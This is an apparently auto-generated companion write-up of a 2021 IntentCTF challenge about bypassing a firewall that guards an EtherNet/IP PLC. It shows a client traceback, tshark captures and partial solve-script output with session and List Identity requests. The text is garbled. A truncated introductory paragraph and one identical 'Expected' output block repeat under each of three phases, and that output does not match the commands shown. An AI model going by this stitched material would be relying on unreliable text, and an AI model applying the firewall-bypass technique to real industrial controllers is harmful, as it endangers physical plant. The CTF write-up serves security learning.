# No Identity For You

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4183AD6BEC77401`
> Repository: Dvd848/CTFs
> Original path: 2021_IntentCTF/No_Identity_For_You.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_IntentCTF/No_Identity_For_You.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** 2021 IntentCTF
**Difficulty:** 

## Description

I don't want hackers to steal my identity so I added a firewall for my PLC! can you bypass it? Host: scada-enip-fw.chal.intentsummit.org Port: 44818

## Concept

I don't want hackers to steal my identity so I added a firewall for my PLC! can you bypass it? Host: scada-enip-fw.chal.intentsummit.org Port: 44818

## Objective

Reproduce the documented solution for No Identity For You and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, file, wireshark, tshark

## Phases

### exploitation: Solution

SCADA stands for *Supervisory control and data acquisition*: Supervisory control and data acquisition (SCADA) is a control system architecture comprising computers, networked data communications and graphical user interfaces for high-level supervision of machines and processes. It also covers sensors and other devices, such as programmable logic controllers, which interface with process plant or machinery (Source) The challenge port is 44818, and searching for it we find that it is used for "Eth

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ python3 -m cpppo.server.enip.client --list-identity -a scada-enip-fw.chal.intentsummit.org:44818
Traceback (most recent call last):
  File "/usr/lib/python3.9/runpy.py", line 197, in _run_module_as_main
    return _run_code(code, main_globals, None,
  File "/usr/lib/python3.9/runpy.py", line 87, in _run_code
    exec(code, run_globals)
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/server/enip/client.py", line 2248, in 
    sys.exit( main() )
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/server/enip/client.py", line 2208, in main
    reply,_             = await_response( connection, timeout=remains )
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/server/enip/client.py", line 1210, in await_response
    for response in cli: # if StopIteration raised immediately, defaults to {} signalling completion
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/server/enip/client.py", line 597, in __next__
    for mch,sta in self.engine:
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/automata.py", line 687, in run
    for which,state in self.delegate(
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/automata.py", line 1272, in delegate
    for which,target in submach: # 75% of runtime is spent inside 'run'
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/automata.py", line 687, in run
    for which,state in self.delegate(
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/automata.py", line 1272, in delegate
    for which,target in submach: # 75% of runtime is spent inside 'run'
  File "/home/user/.local/lib/python3.9/site-packages/cpppo/automata.py", line 652, in run
    assert crumb not in seen, \
AssertionError: ((byte)) detected no progress before finding acceptable symbol
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ python3 solve.py
[+] Opening connection to scada-enip-fw.chal.intentsummit.org on port 44818: Done
[*] Sending 'Register Session' request:
    00000000  65 00 04 00  00 00 00 00  00 00 00 00  00 00 00 00  │e···│····│····│····│
    00000010  00 00 00 00  00 00 00 00  01 00 00 00               │····│····│····│
    0000001c
[*] Received 'Register Session' response:
    Container:
        command = Container:
            RegisterSession = True
        length = 4
        session_handle = 2095216381
        status = 0
        sender_context = b'\x00\x00\x00\x00\x00\x00\x00\x00' (total 8)
        options = 0
        data = b'\x01\x00\x00\x00' (total 4)
[*] Session handle: 0x7ce276fd
[*] Single 'List Identity' request:
    00000000  63 00 00 00  fd 76 e2 7c  00 00 00 00  00 00 00 00  │c···│·v·|│····│····│
    00000010  00 00 00 00  00 00 00 00                            │····│····│
    00000018
[*] Sending 100 concatenated messages

### exploitation: Solution (command 2)

SCADA stands for *Supervisory control and data acquisition*: Supervisory control and data acquisition (SCADA) is a control system architecture comprising computers, networked data communications and graphical user interfaces for high-level supervision of machines and processes. It also covers sensors and other devices, such as programmable logic controllers, which interface with process plant or machinery (Source) The challenge port is 44818, and searching for it we find that it is used for "Eth

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ tshark -r capture.pcapng
    1 0.000000000    {target_ip} → {target_ip}  DNS 95 Standard query 0xabc6 A scada-enip-fw.chal.intentsummit.org
    2 0.000308342    {target_ip} → {target_ip}  DNS 95 Standard query 0x80c3 AAAA scada-enip-fw.chal.intentsummit.org
    3 0.093594153  {target_ip} → {target_ip}    DNS 214 Standard query response 0xabc6 A scada-enip-fw.chal.intentsummit.org CNAME a3d210b00bdaf4799b16500a4e0efbb4-733887624.eu-central-1.elb.amazonaws.com A {target_ip} A {target_ip}
    4 0.173791656  {target_ip} → {target_ip}    DNS 266 Standard query response 0x80c3 AAAA scada-enip-fw.chal.intentsummit.org CNAME a3d210b00bdaf4799b16500a4e0efbb4-733887624.eu-central-1.elb.amazonaws.com SOA ns-1689.awsdns-19.co.uk
    5 0.174115987    {target_ip} → {target_ip} TCP 74 44876 → 44818 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM=1 TSval=1177358650 TSecr=0 WS=128
    6 0.238554656 {target_ip} → {target_ip}    TCP 60 44818 → 44876 [SYN, ACK] Seq=0 Ack=1 Win=65535 Len=0 MSS=1460
    7 0.238590896    {target_ip} → {target_ip} TCP 54 44876 → 44818 [ACK] Seq=1 Ack=1 Win=64240 Len=0
    8 0.327335435    {target_ip} → {target_ip} ENIP 82 Register Session (Req), Session: 0x00000000
    9 0.327998885 {target_ip} → {target_ip}    TCP 60 44818 → 44876 [ACK] Seq=1 Ack=29 Win=65535 Len=0
   10 0.394147918 {target_ip} → {target_ip}    ENIP 82 Register Session (Rsp), Session: 0x0E08357D
   11 0.394167074    {target_ip} → {target_ip} TCP 54 44876 → 44818 [ACK] Seq=29 Ack=29 Win=64212 Len=0
   12 0.397414728    {target_ip} → {target_ip} ENIP 78 List Identity (Req)
   13 0.398110524 {target_ip} → {target_ip}    TCP 60 44818 → 44876 [ACK] Seq=29 Ack=53 Win=65535 Len=0
   14 0.461543646 {target_ip} → {target_ip}    TCP 83 44818 → 44876 [PSH, ACK] Seq=29 Ack=53 Win=65535 Len=29 [TCP segment of a reassembled PDU]
   15 0.461563186    {target_ip} → {target_ip} TCP 54 44876 → 44818 [ACK] Seq=53 Ack=58 Win=64183 Len=0
   16 0.463393775 {target_ip} → {target_ip}    TCP 60 44818 → 44876 [FIN, ACK] Seq=58 Ack=53 Win=65535 Len=0
   17 0.512369710    {target_ip} → {target_ip} TCP 54 44876 → 44818 [ACK] Seq=53 Ack=59 Win=64182 Len=0
   18 0.516765289    {target_ip} → {target_ip} TCP 54 44876 → 44818 [FIN, ACK] Seq=53 Ack=59 Win=64182 Len=0
   19 0.519388473 {target_ip} → {target_ip}    TCP 60 44818 → 44876 [ACK] Seq=59 Ack=54 Win=65535 Len=0
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ python3 solve.py
[+] Opening connection to scada-enip-fw.chal.intentsummit.org on port 44818: Done
[*] Sending 'Register Session' request:
    00000000  65 00 04 00  00 00 00 00  00 00 00 00  00 00 00 00  │e···│····│····│····│
    00000010  00 00 00 00  00 00 00 00  01 00 00 00               │····│····│····│
    0000001c
[*] Received 'Register Session' response:
    Container:
        command = Container:
            RegisterSession = True
        length = 4
        session_handle = 2095216381
        status = 0
        sender_context = b'\x00\x00\x00\x00\x00\x00\x00\x00' (total 8)
        options = 0
        data = b'\x01\x00\x00\x00' (total 4)
[*] Session handle: 0x7ce276fd
[*] Single 'List Identity' request:
    00000000  63 00 00 00  fd 76 e2 7c  00 00 00 00  00 00 00 00  │c···│·v·|│····│····│
    00000010  00 00 00 00  00 00 00 00                            │····│····│
    00000018
[*] Sending 100 concatenated messages

### exploitation: Solution (command 3)

SCADA stands for *Supervisory control and data acquisition*: Supervisory control and data acquisition (SCADA) is a control system architecture comprising computers, networked data communications and graphical user interfaces for high-level supervision of machines and processes. It also covers sensors and other devices, such as programmable logic controllers, which interface with process plant or machinery (Source) The challenge port is 44818, and searching for it we find that it is used for "Eth

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ tshark -r capture.pcapng -Y "frame.number == 8" -V | tail -n 12
EtherNet/IP (Industrial Protocol), Session: 0x00000000, Register Session
    Encapsulation Header
        Command: Register Session (0x0065)
        Length: 4
        Session Handle: 0x00000000
        Status: Success (0x00000000)
        Sender Context: 0000000000000000
        Options: 0x00000000
    Command Specific Data
        Protocol Version: 1
        Option Flags: 0x0000
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/intent/No_Identity_For_You]
└─$ python3 solve.py
[+] Opening connection to scada-enip-fw.chal.intentsummit.org on port 44818: Done
[*] Sending 'Register Session' request:
    00000000  65 00 04 00  00 00 00 00  00 00 00 00  00 00 00 00  │e···│····│····│····│
    00000010  00 00 00 00  00 00 00 00  01 00 00 00               │····│····│····│
    0000001c
[*] Received 'Register Session' response:
    Container:
        command = Container:
            RegisterSession = True
        length = 4
        session_handle = 2095216381
        status = 0
        sender_context = b'\x00\x00\x00\x00\x00\x00\x00\x00' (total 8)
        options = 0
        data = b'\x01\x00\x00\x00' (total 4)
[*] Session handle: 0x7ce276fd
[*] Single 'List Identity' request:
    00000000  63 00 00 00  fd 76 e2 7c  00 00 00 00  00 00 00 00  │c···│·v·|│····│····│
    00000010  00 00 00 00  00 00 00 00                            │····│····│
    00000018
[*] Sending 100 concatenated messages

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_IntentCTF/No_Identity_For_You.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_IntentCTF/No_Identity_For_You.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
